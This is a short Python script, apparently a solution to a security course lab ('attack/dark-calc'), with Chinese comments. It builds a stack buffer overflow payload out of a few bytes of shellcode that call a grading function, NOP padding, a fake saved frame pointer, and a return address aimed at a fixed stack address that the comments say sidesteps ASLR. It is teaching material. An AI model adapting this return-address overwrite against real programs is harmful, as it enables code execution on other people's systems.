#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc"""

import struct
import sys

# dark-calc 的栈被 init_fixed_stack() mmap 到固定地址 0x721000000000，大小 0x802000，
# 栈顶是 0x721000801000，所以 input() 的 rbp 恒为 0x721000800fe0，
# expression 在 rbp-0x10 = 0x721000800fd0，与 ASLR 无关

shellcode  = bytes.fromhex("bf04000000")       # mov edi, 4
shellcode += bytes.fromhex("b8871a4000")       # mov eax, 0x401a87  (grade_eval)
shellcode += bytes.fromhex("ffd0")             # call rax

payload  = shellcode.ljust(16, b"\x90")        # 剩下的补 nop
payload += b"B" * 8                            # saved rbp
payload += struct.pack("<Q", 0x721000800fd0)   # 返回地址 -> 栈上的 shellcode

sys.stdout.buffer.write(payload)
